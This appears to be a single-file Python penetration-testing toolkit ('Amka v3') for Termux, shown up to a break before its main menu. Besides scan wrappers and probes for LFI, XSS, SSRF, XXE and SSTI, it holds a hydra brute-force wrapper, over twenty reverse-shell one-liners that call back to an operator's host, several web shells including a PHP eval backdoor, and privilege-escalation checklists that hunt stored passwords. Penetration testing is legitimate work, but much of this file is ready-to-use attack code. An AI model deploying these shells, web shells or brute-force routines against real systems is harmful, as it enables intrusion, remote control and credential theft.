#!/usr/bin/env python3
"""
Amka v3 — All-in-one Penetration Testing Toolkit
Single file. No local imports. Runs on Termux (Android).
Author: Amka Project
"""
# ─────────────────────────────────────────────────────────────
#  STANDARD LIBRARY ONLY for core logic (rich for UI)
# ─────────────────────────────────────────────────────────────
import sys
import os
import subprocess
import shutil
import json
import shlex
from datetime import datetime
from pathlib import Path
from dataclasses import dataclass, field
from typing import Optional

# ── Rich UI ──────────────────────────────────────────────────
try:
    from rich.console import Console
    from rich.panel import Panel
    from rich.table import Table
    from rich.prompt import Prompt, Confirm
    from rich.text import Text
    from rich import box
    HAS_RICH = True
except ImportError:
    HAS_RICH = False
    print("[!] rich not installed. Run: pip install rich")
    sys.exit(1)

console = Console()

# ═══════════════════════════════════════════════════════════════
#  CONFIG
# ═══════════════════════════════════════════════════════════════
VERSION     = "3.0"
REPORTS_DIR = Path.home() / "amka" / "reports"

TOOL_LIST = [
    "nmap", "curl", "whois", "host", "ffuf", "whatweb",
    "nikto", "nuclei", "sqlmap", "hydra",
    "subfinder", "amass", "sslyze", "arjun", "wpscan",
    "msfvenom", "netcat",
]

SEVERITY_COLOR = {
    "critical": "#e74c3c",
    "high":     "#e67e22",
    "medium":   "#f1c40f",
    "low":      "#2ecc71",
    "info":     "#3498db",
}

BANNER = r"""
     _       __  __  _  __    _
    / \   _ |  \/  || |/ /   / \
   / _ \ | \/ |\/| || ' /   / _ \
  / ___ \|_|  |  | || . \  / ___ \
 /_/   \_(_)  |_| |_|_|\_\/_/   \_\
         v3  — zero to hero
"""

# ═══════════════════════════════════════════════════════════════
#  DATA CLASSES
# ═══════════════════════════════════════════════════════════════
@dataclass
class RunResult:
    command:      list
    returncode:   int
    stdout:       str
    stderr:       str
    tool_missing: bool = False


@dataclass
class HistoryEntry:
    module:     str
    action:     str
    target:     str
    returncode: int
    timestamp:  str = field(default_factory=lambda: datetime.now().isoformat())


# ═══════════════════════════════════════════════════════════════
#  SESSION
# ═══════════════════════════════════════════════════════════════
class Session:
    def __init__(self):
        self.target:  str               = ""
        self.history: list[HistoryEntry] = []

    def set_target(self, t: str):
        self.target = t.strip()

    def has_target(self) -> bool:
        return bool(self.target)

    def record(self, module: str, action: str, target: str, returncode: int):
        self.history.append(HistoryEntry(module, action, target, returncode))


SESSION = Session()


# ═══════════════════════════════════════════════════════════════
#  RUNNER
# ═══════════════════════════════════════════════════════════════
def tool_available(name: str) -> bool:
    return shutil.which(name) is not None


def run(cmd: list, timeout: int = 300, env=None) -> RunResult:
    tool = cmd[0]
    if not tool_available(tool):
        return RunResult(
            command=cmd, returncode=-1, stdout="",
            stderr=f"Tool not found: {tool}  →  pkg install {tool}  or  pip install {tool}",
            tool_missing=True,
        )
    try:
        proc = subprocess.run(
            cmd, capture_output=True, text=True, timeout=timeout, env=env
        )
        return RunResult(cmd, proc.returncode, proc.stdout, proc.stderr)
    except subprocess.TimeoutExpired:
        return RunResult(cmd, -1, "", f"Timeout after {timeout}s")
    except Exception as e:
        return RunResult(cmd, -1, "", str(e))


# ═══════════════════════════════════════════════════════════════
#  REPORTING
# ═══════════════════════════════════════════════════════════════
def _target_safe(target: str) -> str:
    return target.replace("/", "_").replace(":", "_").replace(" ", "_")


def save_report(target: str, module: str, cmd: list,
                result: RunResult, severity: str = "info") -> Path:
    REPORTS_DIR.mkdir(parents=True, exist_ok=True)
    base = REPORTS_DIR / f"{_target_safe(target)}_{datetime.now().strftime('%Y%m%d_%H%M%S')}"
    base.mkdir(parents=True, exist_ok=True)

    entry = {
        "target": target, "module": module, "command": cmd,
        "returncode": result.returncode, "stdout": result.stdout,
        "stderr": result.stderr, "severity": severity,
        "timestamp": datetime.now().isoformat(),
    }
    with open(base / f"{module}.json", "w") as f:
        json.dump(entry, f, indent=2)

    with open(base / f"{module}.md", "w") as f:
        f.write(f"# Amka Report — {module}\n\n")
        f.write(f"**Target:** {target}  \n**Command:** `{' '.join(cmd)}`  \n")
        f.write(f"**Exit:** {result.returncode}  \n**Severity:** {severity.upper()}  \n")
        f.write(f"**Time:** {entry['timestamp']}\n\n## Output\n\n```\n")
        f.write(result.stdout or "(no output)")
        f.write("\n```\n")
        if result.stderr:
            f.write(f"\n## Stderr\n\n```\n{result.stderr}\n```\n")
    return base


def build_html_report(target: str) -> Optional[Path]:
    REPORTS_DIR.mkdir(parents=True, exist_ok=True)
    safe = _target_safe(target)
    entries = []
    for d in sorted(REPORTS_DIR.iterdir()):
        if not d.is_dir() or not d.name.startswith(safe):
            continue
        for jf in d.glob("*.json"):
            try:
                entries.append(json.loads(jf.read_text()))
            except Exception:
                pass
    if not entries:
        return None

    rows = ""
    for e in entries:
        sev   = e.get("severity", "info")
        color = SEVERITY_COLOR.get(sev, "#3498db")
        out   = (e.get("stdout") or "(no output)").replace("<","&lt;").replace(">","&gt;")
        err   = (e.get("stderr") or "").replace("<","&lt;").replace(">","&gt;")
        cmd   = " ".join(e.get("command", []))
        rows += f"""
        <div class="card">
          <div class="card-header" style="border-left:5px solid {color};">
            <span class="badge" style="background:{color};">{sev.upper()}</span>
            <strong>{e.get('module','')}</strong>
            <span class="ts">{e.get('timestamp','')}</span>
          </div>
          <div class="card-body">
            <p><b>Target:</b> {e.get('target','')} &nbsp;|&nbsp; <b>Exit:</b> {e.get('returncode','')}</p>
            <p><b>Command:</b> <code>{cmd}</code></p>
            <pre>{out}</pre>
            {"<details><summary>Stderr</summary><pre>"+err+"</pre></details>" if err else ""}
          </div>
        </div>"""

    html = f"""<!DOCTYPE html><html lang="en"><head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Amka Report — {target}</title>
<style>
body{{font-family:monospace;background:#0d1117;color:#c9d1d9;margin:0;padding:20px;}}
h1{{color:#58a6ff;border-bottom:1px solid #30363d;padding-bottom:10px;}}
.meta{{color:#8b949e;margin-bottom:20px;}}
.card{{background:#161b22;border:1px solid #30363d;border-radius:6px;margin-bottom:16px;overflow:hidden;}}
.card-header{{padding:12px 16px;background:#1c2128;display:flex;align-items:center;gap:10px;flex-wrap:wrap;}}
.card-body{{padding:16px;}}
.badge{{padding:2px 8px;border-radius:12px;font-size:11px;color:#fff;font-weight:bold;}}
.ts{{margin-left:auto;color:#8b949e;font-size:12px;}}
pre{{background:#0d1117;padding:12px;border-radius:4px;overflow-x:auto;white-space:pre-wrap;
     word-break:break-all;font-size:12px;border:1px solid #30363d;}}
code{{background:#0d1117;padding:2px 6px;border-radius:3px;font-size:12px;}}
details summary{{cursor:pointer;color:#58a6ff;margin-top:8px;}}
p{{margin:4px 0;font-size:13px;}}
</style></head><body>
<h1>🔥 Amka Pentest Report v{VERSION}</h1>
<div class="meta"><strong>Target:</strong> {target} &nbsp;|&nbsp;
<strong>Scans:</strong> {len(entries)} &nbsp;|&nbsp;
<strong>Generated:</strong> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</div>
{rows}</body></html>"""

    out_path = REPORTS_DIR / f"{safe}_REPORT.html"
    out_path.write_text(html)
    return out_path


# ═══════════════════════════════════════════════════════════════
#  HELPERS
# ═══════════════════════════════════════════════════════════════
def _url(target: str) -> str:
    return target if target.startswith("http") else f"http://{target}"


def _host(target: str) -> str:
    return target.replace("http://","").replace("https://","").split("/")[0].split(":")[0]


def _domain(target: str) -> str:
    return _host(target)


# ═══════════════════════════════════════════════════════════════
#  MODULE: RECON
# ═══════════════════════════════════════════════════════════════
def recon_nmap_quick(target: str)    -> RunResult:
    return run(["nmap","-sV","-T4","--open", _host(target)], 180)

def recon_nmap_full(target: str)     -> RunResult:
    return run(["nmap","-sV","-p-","-T4","--open", _host(target)], 900)

def recon_nmap_vuln(target: str)     -> RunResult:
    return run(["nmap","--script","vuln", _host(target)], 400)

def recon_nmap_all_scripts(target: str) -> RunResult:
    return run(["nmap","-sC","-sV","-O","--open", _host(target)], 400)

def recon_whois(target: str)         -> RunResult:
    return run(["whois", _domain(target)], 30)

def recon_dns(target: str)           -> RunResult:
    return run(["host","-a", _domain(target)], 15)

def recon_dns_zone_transfer(target: str) -> RunResult:
    domain = _domain(target)
    return run(["nmap","--script","dns-zone-transfer","--script-args",
                f"dns-zone-transfer.domain={domain}", _host(target)], 60)

def recon_banner_grab(target: str)   -> RunResult:
    return run(["nmap","-sV","-p",
        "21,22,23,25,53,80,110,143,443,445,3306,3389,5432,6379,8080,8443,27017",
        "--open", _host(target)], 120)

def recon_subfinder(target: str)     -> RunResult:
    return run(["subfinder","-d", _domain(target),"-silent"], 300)

def recon_amass(target: str)         -> RunResult:
    return run(["amass","enum","-passive","-d", _domain(target)], 600)

def recon_http_methods(target: str)  -> RunResult:
    return run(["nmap","-p","80,443,8080,8443","--script","http-methods", _host(target)], 60)

def recon_traceroute(target: str)    -> RunResult:
    return run(["nmap","--traceroute","-Pn", _host(target)], 60)

def recon_os_detect(target: str)     -> RunResult:
    return run(["nmap","-O","--osscan-guess", _host(target)], 120)

def recon_smb_enum(target: str)      -> RunResult:
    return run(["nmap","--script",
        "smb-enum-shares,smb-enum-users,smb-os-discovery","-p","445", _host(target)], 120)

def recon_snmp_enum(target: str)     -> RunResult:
    return run(["nmap","-sU","-p","161","--script","snmp-info,snmp-sysdescr", _host(target)], 120)

def recon_ftp_anon(target: str)      -> RunResult:
    return run(["nmap","--script","ftp-anon,ftp-bounce","-p","21", _host(target)], 60)

RECON_ACTIONS = {
    "1":  ("Nmap quick scan (top 1000 ports, -sV)",         recon_nmap_quick),
    "2":  ("Nmap full scan (all 65535 ports)",              recon_nmap_full),
    "3":  ("Nmap vuln script scan",                         recon_nmap_vuln),
    "4":  ("Nmap default scripts + OS detect (-sC -sV -O)", recon_nmap_all_scripts),
    "5":  ("Banner grab (top service ports)",               recon_banner_grab),
    "6":  ("Whois lookup",                                  recon_whois),
    "7":  ("DNS lookup (host -a)",                          recon_dns),
    "8":  ("DNS zone transfer attempt",                     recon_dns_zone_transfer),
    "9":  ("Subdomain enum (subfinder)",                    recon_subfinder),
    "10": ("Subdomain enum (amass passive)",                recon_amass),
    "11": ("HTTP methods probe",                            recon_http_methods),
    "12": ("Traceroute (nmap)",                             recon_traceroute),
    "13": ("OS detection (nmap -O)",                        recon_os_detect),
    "14": ("SMB enumeration (shares, users, OS)",           recon_smb_enum),
    "15": ("SNMP enumeration",                              recon_snmp_enum),
    "16": ("FTP anonymous login check",                     recon_ftp_anon),
}


# ═══════════════════════════════════════════════════════════════
#  MODULE: WEB
# ═══════════════════════════════════════════════════════════════
def web_headers(target: str) -> RunResult:
    return run(["curl","-sI","--max-time","10", _url(target)], 15)

def web_http_methods(target: str) -> RunResult:
    url = _url(target)
    lines = []
    for method in ["OPTIONS","PUT","DELETE","TRACE","PATCH","CONNECT"]:
        r = run(["curl","-s","-o","/dev/null","-w",f"{method}: %{{http_code}}",
                 "-X", method,"--max-time","8", url], 12)
        lines.append(r.stdout.strip())
    return RunResult(["http-methods-probe", url], 0, "\n".join(lines), "")

def web_whatweb(target: str) -> RunResult:
    return run(["whatweb","-a","3", _url(target)], 60)

def web_ffuf_dirs(target: str) -> RunResult:
    wl = "/data/data/com.termux/files/usr/share/wordlists/dirb/common.txt"
    if not Path(wl).exists():
        wl = str(Path.home() / "wordlists" / "common.txt")
    return run(["ffuf","-u",f"{_url(target)}/FUZZ","-w", wl,
                "-mc","200,201,204,301,302,403","-t","50","-s"], 300)

def web_ffuf_vhosts(target: str) -> RunResult:
    wl = "/data/data/com.termux/files/usr/share/wordlists/dirb/common.txt"
    return run(["ffuf","-u", _url(target),"-H",f"Host: FUZZ.{_domain(target)}",
                "-w", wl,"-mc","200,301,302","-s"], 300)

def web_nikto(target: str) -> RunResult:
    return run(["nikto","-h", _url(target)], 300)

def web_ssl_audit(target: str) -> RunResult:
    return run(["sslyze","--regular", _host(target)], 120)

def web_arjun(target: str) -> RunResult:
    return run(["arjun","-u", _url(target)], 300)

def web_wpscan(target: str) -> RunResult:
    return run(["wpscan","--url", _url(target),"--enumerate","u,p,t","--no-banner"], 300)

def web_open_redirect(target: str) -> RunResult:
    url = _url(target)
    payloads = ["next","url","redirect","return","to","goto","dest","destination","redir"]
    lines = []
    for p in payloads:
        test = f"{url}?{p}=https://evil.com"
        r = run(["curl","-s","-o","/dev/null","-w","%{http_code} %{redirect_url}",
                 "-L","--max-redirs","3","--max-time","8", test], 12)
        lines.append(f"{p:12} → {r.stdout.strip()}")
    return RunResult(["open-redirect-check", url], 0, "\n".join(lines), "")

def web_cors_check(target: str) -> RunResult:
    url = _url(target)
    r = run(["curl","-s","-I","-H","Origin: https://evil.com","--max-time","10", url], 15)
    findings = []
    for line in r.stdout.splitlines():
        if "access-control" in line.lower():
            findings.append(line.strip())
    output = "\n".join(findings) if findings else "No CORS headers found."
    return RunResult(["cors-check", url], 0, output, "")

def web_clickjacking_check(target: str) -> RunResult:
    url = _url(target)
    r = run(["curl","-sI","--max-time","10", url], 15)
    findings = []
    has_xfo = any("x-frame-options" in l.lower() for l in r.stdout.splitlines())
    has_csp = any("content-security-policy" in l.lower() for l in r.stdout.splitlines())
    if not has_xfo:
        findings.append("[VULN] X-Frame-Options header missing — clickjacking possible")
    else:
        findings.append("[OK] X-Frame-Options present")
    if not has_csp:
        findings.append("[WARN] Content-Security-Policy missing")
    else:
        findings.append("[OK] Content-Security-Policy present")
    return RunResult(["clickjacking-check", url], 0, "\n".join(findings), "")

def web_security_headers(target: str) -> RunResult:
    url = _url(target)
    r = run(["curl","-sI","--max-time","10", url], 15)
    checked = [
        "Strict-Transport-Security",
        "Content-Security-Policy",
        "X-Frame-Options",
        "X-Content-Type-Options",
        "Referrer-Policy",
        "Permissions-Policy",
        "X-XSS-Protection",
    ]
    lines = []
    hdrs_lower = r.stdout.lower()
    for h in checked:
        present = h.lower() in hdrs_lower
        icon = "[OK]   " if present else "[MISS] "
        lines.append(f"{icon} {h}")
    return RunResult(["security-headers", url], 0, "\n".join(lines), "")

WEB_ACTIONS = {
    "1":  ("HTTP response headers",                    web_headers),
    "2":  ("HTTP methods probe (OPTIONS/PUT/DELETE…)", web_http_methods),
    "3":  ("Technology fingerprint (whatweb)",         web_whatweb),
    "4":  ("Directory fuzz (ffuf)",                    web_ffuf_dirs),
    "5":  ("VHost fuzz (ffuf)",                        web_ffuf_vhosts),
    "6":  ("Nikto web scanner",                        web_nikto),
    "7":  ("SSL/TLS audit (sslyze)",                   web_ssl_audit),
    "8":  ("Parameter discovery (arjun)",              web_arjun),
    "9":  ("WordPress scanner (wpscan)",               web_wpscan),
    "10": ("Open redirect check",                      web_open_redirect),
    "11": ("CORS misconfiguration check",              web_cors_check),
    "12": ("Clickjacking check",                       web_clickjacking_check),
    "13": ("Security headers audit",                   web_security_headers),
}


# ═══════════════════════════════════════════════════════════════
#  MODULE: VULN SCAN
# ═══════════════════════════════════════════════════════════════
def vuln_nuclei(target: str) -> RunResult:
    return run(["nuclei","-u", _url(target),"-severity","medium,high,critical","-silent"], 600)

def vuln_nuclei_full(target: str) -> RunResult:
    return run(["nuclei","-u", _url(target),"-silent"], 900)

def vuln_sqlmap_crawl(target: str) -> RunResult:
    return run(["sqlmap","-u", _url(target),"--batch","--crawl=2","--level=2","--risk=1"], 600)

def vuln_sqlmap_forms(target: str) -> RunResult:
    return run(["sqlmap","-u", _url(target),"--batch","--forms","--level=3","--risk=2"], 600)

def vuln_lfi(target: str) -> RunResult:
    url = _url(target)
    payloads = [
        "../../../../etc/passwd",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "..%2F..%2F..%2Fetc%2Fpasswd",
        "../../../../windows/win.ini",
        "/proc/self/environ",
        "php://filter/convert.base64-encode/resource=index.php",
    ]
    params = ["file","page","path","include","doc","template","load","view","content"]
    findings = []
    for param in params:
        for payload in payloads:
            test = f"{url}?{param}={payload}"
            r = run(["curl","-s","--max-time","8","-L", test], 12)
            if r.stdout and ("root:x:" in r.stdout or "[extensions]" in r.stdout
                             or "daemon:" in r.stdout):
                findings.append(f"[CRITICAL] LFI confirmed: {param}={payload}")
                break
    output = "\n".join(findings) if findings else "No LFI indicators found."
    return RunResult(["lfi-test", url], 0, output, "")

def vuln_rfi(target: str) -> RunResult:
    url = _url(target)
    params = ["file","page","path","include","url","src","load"]
    findings = []
    for param in params:
        test = f"{url}?{param}=http://example.com/"
        r = run(["curl","-s","--max-time","8","-L", test], 12)
        if r.stdout and "Example Domain" in r.stdout:
            findings.append(f"[CRITICAL] RFI confirmed via param: {param}")
    output = "\n".join(findings) if findings else "No RFI indicators found."
    return RunResult(["rfi-test", url], 0, output, "")

def vuln_xss_reflect(target: str) -> RunResult:
    url = _url(target)
    payload = "<script>alert('amka')</script>"
    params = ["q","search","s","query","keyword","name","input","data","value","msg"]
    findings = []
    for param in params:
        import urllib.parse
        encoded = urllib.parse.quote(payload)
        test = f"{url}?{param}={encoded}"
        r = run(["curl","-s","--max-time","8", test], 12)
        if r.stdout and "alert('amka')" in r.stdout:
            findings.append(f"[HIGH] Reflected XSS confirmed: {param}")
    output = "\n".join(findings) if findings else "No reflected XSS found in common params."
    return RunResult(["xss-reflect", url], 0, output, "")

def vuln_ssrf(target: str) -> RunResult:
    url = _url(target)
    ssrf_payloads = [
        "http://169.254.169.254/latest/meta-data/",   # AWS metadata
        "http://metadata.google.internal/",            # GCP metadata
        "http://localhost/",
        "http://127.0.0.1/",
        "http://0.0.0.0/",
        "http://[::1]/",
    ]
    params = ["url","dest","redirect","next","path","src","href","data","load","fetch"]
    findings = []
    for param in params:
        for ssrf in ssrf_payloads:
            import urllib.parse
            test = f"{url}?{param}={urllib.parse.quote(ssrf)}"
            r = run(["curl","-s","--max-time","8", test], 12)
            if r.stdout and len(r.stdout) > 50:
                findings.append(f"[HIGH?] Possible SSRF response via {param}={ssrf} ({len(r.stdout)}B)")
                break
    output = "\n".join(findings) if findings else "No SSRF indicators found in common params."
    return RunResult(["ssrf-test", url], 0, output, "")

def vuln_xxe(target: str) -> RunResult:
    """Send a basic XXE payload to the target POST endpoint."""
    url = _url(target)
    xxe_payload = (
        '<?xml version="1.0"?><!DOCTYPE foo ['
        '<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        '<data>&xxe;</data>'
    )
    r = run(["curl","-s","-X","POST","--max-time","10",
             "-H","Content-Type: application/xml",
             "-d", xxe_payload, url], 15)
    findings = []
    if r.stdout and "root:x:" in r.stdout:
        findings.append("[CRITICAL] XXE confirmed — /etc/passwd returned")
    elif r.stdout and len(r.stdout) > 20:
        findings.append(f"[INFO] Got {len(r.stdout)}B response — review manually")
    output = "\n".join(findings) if findings else "No XXE indicators found."
    return RunResult(["xxe-test", url], 0, output, r.stderr)

def vuln_ssti(target: str) -> RunResult:
    url = _url(target)
    # Common SSTI detection payloads for various engines
    payloads = {
        "{{7*7}}":        "49",
        "${7*7}":         "49",
        "#{7*7}":         "49",
        "<%= 7*7 %>":     "49",
        "{{7*'7'}}":      "7777777",
        "${7*'7'}":       "7777777",
    }
    params = ["name","template","msg","search","query","input","data","value"]
    findings = []
    for param in params:
        for payload, expected in payloads.items():
            import urllib.parse
            test = f"{url}?{param}={urllib.parse.quote(payload)}"
            r = run(["curl","-s","--max-time","8", test], 12)
            if r.stdout and expected in r.stdout:
                findings.append(f"[CRITICAL] SSTI confirmed: {param}={payload} → {expected}")
                break
    output = "\n".join(findings) if findings else "No SSTI indicators found."
    return RunResult(["ssti-test", url], 0, output, "")

def vuln_subdomain_takeover(target: str) -> RunResult:
    """Check for subdomain takeover fingerprints in CNAME/response."""
    domain = _domain(target)
    r_cname = run(["host","-t","CNAME", domain], 15)
    cname_out = r_cname.stdout

    fingerprints = [
        ("GitHub Pages",      "There isn't a GitHub Pages site here"),
        ("Heroku",            "No such app"),
        ("Shopify",           "Sorry, this shop is currently unavailable"),
        ("Fastly",            "Fastly error: unknown domain"),
        ("AWS S3",            "NoSuchBucket"),
        ("Azure",             "404 Web Site not found"),
        ("Surge.sh",          "project not found"),
        ("Cargo",             "404 Not Found"),
        ("Tumblr",            "There's nothing here"),
    ]

    r_body = run(["curl","-s","--max-time","10", _url(target)], 15)
    findings = []
    for service, fp in fingerprints:
        if fp.lower() in r_body.stdout.lower():
            findings.append(f"[HIGH] Possible {service} subdomain takeover — fingerprint matched")

    if cname_out:
        findings.append(f"CNAME: {cname_out.strip()}")

    output = "\n".join(findings) if findings else "No subdomain takeover fingerprints found."
    return RunResult(["subdomain-takeover", _url(target)], 0, output, "")

VULN_ACTIONS = {
    "1":  ("Nuclei (medium/high/critical)",      vuln_nuclei),
    "2":  ("Nuclei full (all severities)",       vuln_nuclei_full),
    "3":  ("SQLmap crawl injection",             vuln_sqlmap_crawl),
    "4":  ("SQLmap forms injection",             vuln_sqlmap_forms),
    "5":  ("LFI / path traversal tester",        vuln_lfi),
    "6":  ("RFI tester",                         vuln_rfi),
    "7":  ("Reflected XSS tester",               vuln_xss_reflect),
    "8":  ("SSRF tester",                        vuln_ssrf),
    "9":  ("XXE injection tester",               vuln_xxe),
    "10": ("SSTI tester (Jinja2/Twig/EL/ERB)",  vuln_ssti),
    "11": ("Subdomain takeover check",           vuln_subdomain_takeover),
}


# ═══════════════════════════════════════════════════════════════
#  MODULE: CREDS
# ═══════════════════════════════════════════════════════════════
def creds_hydra(target: str, service: str, userlist: str, passlist: str,
                extra: list = None) -> RunResult:
    cmd = ["hydra","-L", userlist,"-P", passlist,"-t","4","-V"]
    if extra:
        cmd += extra
    cmd += [target, service]
    return run(cmd, 600)


CREDS_SERVICES = {
    "1": "ssh",
    "2": "ftp",
    "3": "telnet",
    "4": "smtp",
    "5": "rdp",
    "6": "pop3",
    "7": "imap",
    "8": "mysql",
    "9": "mssql",
}


# ═══════════════════════════════════════════════════════════════
#  MODULE: EXPLOIT / POST
# ═══════════════════════════════════════════════════════════════
REVERSE_SHELLS = {
    "bash":             "bash -i >& /dev/tcp/{ip}/{port} 0>&1",
    "bash_196":         "0<&196;exec 196<>/dev/tcp/{ip}/{port};sh <&196 >&196 2>&196",
    "python3":          "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    "python2":          "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"])'",
    "nc_mkfifo":        "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f",
    "nc_e":             "nc {ip} {port} -e /bin/sh",
    "nc_e_win":         "nc.exe {ip} {port} -e cmd.exe",
    "php":              "php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "php_shell":        "<?php system($_GET['cmd']); ?>",
    "perl":             "perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
    "ruby":             "ruby -rsocket -e 'f=TCPSocket.open(\"{ip}\",{port}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
    "lua":              "lua -e \"require('socket');require('os');t=socket.tcp();t:connect('{ip}','{port}');os.execute('/bin/sh -i <&3 >&3 2>&3');\"",
    "golang":           "echo 'package main;import\"os/exec\";import\"net\";func main(){{l,_:=net.Listen(\"tcp\",\"0.0.0.0:{port}\");for{{c,_:=l.Accept();cmd:=exec.Command(\"/bin/sh\");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}}}}' > /tmp/r.go && go run /tmp/r.go",
    "powershell":       "$c=New-Object System.Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length))-ne 0){{$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$e=([text.encoding]::ASCII).GetBytes($r2);$s.Write($e,0,$e.Length);$s.Flush()}};$c.Close()",
    "msfvenom_lin64":   "msfvenom -p linux/x64/shell_reverse_tcp LHOST={ip} LPORT={port} -f elf -o shell.elf && chmod +x shell.elf",
    "msfvenom_lin86":   "msfvenom -p linux/x86/shell_reverse_tcp LHOST={ip} LPORT={port} -f elf -o shell.elf && chmod +x shell.elf",
    "msfvenom_win64":   "msfvenom -p windows/x64/shell_reverse_tcp LHOST={ip} LPORT={port} -f exe -o shell.exe",
    "msfvenom_win86":   "msfvenom -p windows/shell_reverse_tcp LHOST={ip} LPORT={port} -f exe -o shell.exe",
    "msfvenom_android": "msfvenom -p android/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -o shell.apk",
    "msfvenom_php":     "msfvenom -p php/reverse_php LHOST={ip} LPORT={port} -f raw -o shell.php",
    "msfvenom_war":     "msfvenom -p java/jsp_shell_reverse_tcp LHOST={ip} LPORT={port} -f war -o shell.war",
    "msfvenom_py":      "msfvenom -p python/shell_reverse_tcp LHOST={ip} LPORT={port} -f raw -o shell.py",
}

WEBSHELLS = {
    "php_simple":    "<?php system($_GET['cmd']); ?>",
    "php_full":      "<?php if(isset($_REQUEST['cmd'])){ $cmd=$_REQUEST['cmd']; system($cmd); } ?>",
    "php_b64":       "<?php eval(base64_decode($_POST['code'])); ?>",
    "asp":           "<% Response.Write(CreateObject(\"WScript.Shell\").Exec(Request.QueryString(\"cmd\")).StdOut.ReadAll()) %>",
    "aspx":          '<%@ Page Language="C#" %><script runat="server">void Page_Load(object s,EventArgs e){if(Request["cmd"]!=null){System.Diagnostics.Process p=new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+Request["cmd"];p.StartInfo.RedirectStandardOutput=true;p.StartInfo.UseShellExecute=false;p.Start();Response.Write(p.StandardOutput.ReadToEnd());p.WaitForExit();}}</script>',
    "jsp":           '<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>',
}

LISTENER_HELP = "Start your listener BEFORE sending the shell:\n  nc -lvnp {port}\n  rlwrap nc -lvnp {port}  ← (better: arrow keys work)"

PRIVESC_LINUX = """
=== Linux Privilege Escalation Checklist ===
# Who am I / sudo rights
id; whoami; sudo -l

# SUID binaries
find / -perm -u=s -type f 2>/dev/null

# World-writable files
find / -writable -type f 2>/dev/null | grep -v proc

# Cron jobs
cat /etc/crontab; ls -la /etc/cron.*

# Running processes as root
ps aux | grep root

# Network services
ss -tulpn

# Kernel version (check exploitdb)
uname -a

# Check /etc/passwd for writable
ls -la /etc/passwd /etc/shadow

# Check home dirs
ls -la /home/*

# Check for passwords in env
env | grep -i pass

# GTFObins: https://gtfobins.github.io
"""

PRIVESC_WINDOWS = """
=== Windows Privilege Escalation Checklist ===
# System info
systeminfo

# Current user / privs
whoami /all

# Installed patches
wmic qfe list brief

# Services with weak perms
sc query state= all
accesschk.exe -uwcqv "Everyone" *

# Unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\\windows"

# AlwaysInstallElevated
reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer
reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer

# Stored credentials
cmdkey /list
dir C:\\Users\\*\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\

# Check for passwords in registry
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

# WinPEAS: https://github.com/carlospolop/PEASS-ng
"""

def build_payloads(lhost: str, lport: str) -> str:
    lines = [
        f"=== Amka Reverse Shell Payloads ===",
        f"LHOST: {lhost}  |  LPORT: {lport}\n",
        LISTENER_HELP.format(port=lport),
        "\n" + "="*60 + "\n",
    ]
    for name, tmpl in REVERSE_SHELLS.items():
        payload = tmpl.replace("{ip}", lhost).replace("{port}", lport)
        lines.append(f"[{name}]\n{payload}\n")
    return "\n".join(lines)

def build_webshells() -> str:
    lines = ["=== Amka Web Shells ===\n"]
    for name, code in WEBSHELLS.items():
        lines.append(f"[{name}]\n{code}\n")
    return "\n".join(lines)


# ═══════════════════════════════════════════════════════════════
#  MODULE: NETWORK UTILS
# ═══════════════════════════════════════════════════════════════
def net_ping_sweep(target: str) -> RunResult:
    """Ping sweep the /24 subnet of the given IP."""
    parts = _host(target).split(".")
    if len(parts) == 4:
        base = ".".join(parts[:3])
        return run(["nmap","-sn",f"{base}.0/24"], 120)
    return RunResult(["ping-sweep"], -1, "", "Provide a valid IP for subnet sweep.")

def net_port_knock(target: str) -> RunResult:
    """Banner grab a single custom port."""
    port = Prompt.ask("[cyan]Port to probe[/cyan]", default="80")
    return run(["nmap","-sV","-p", port, _host(target)], 30)

def net_arp_scan(target: str) -> RunResult:
    return run(["nmap","-PR","-sn", _host(target)], 60)

NET_ACTIONS = {
    "1": ("Ping sweep (/24 subnet)",  net_ping_sweep),
    "2": ("Probe single port",        net_port_knock),
    "3": ("ARP scan",                 net_arp_scan),
}


# ═══════════════════════════════════════════════════════════════
#  UI HELPERS
# ═══════════════════════════════════════════════════════════════
def display_result(result: RunResult):
    if result.tool_missing:
        console.print(Panel(result.stderr, title="[red]Tool Missing[/]", style="red"))
        return
    style = "green" if result.returncode == 0 else "yellow"
    if result.stdout:
        console.print(Panel(
            result.stdout[:12000],
            title=f"[{style}]Output (exit {result.returncode})[/]",
            style=style,
        ))
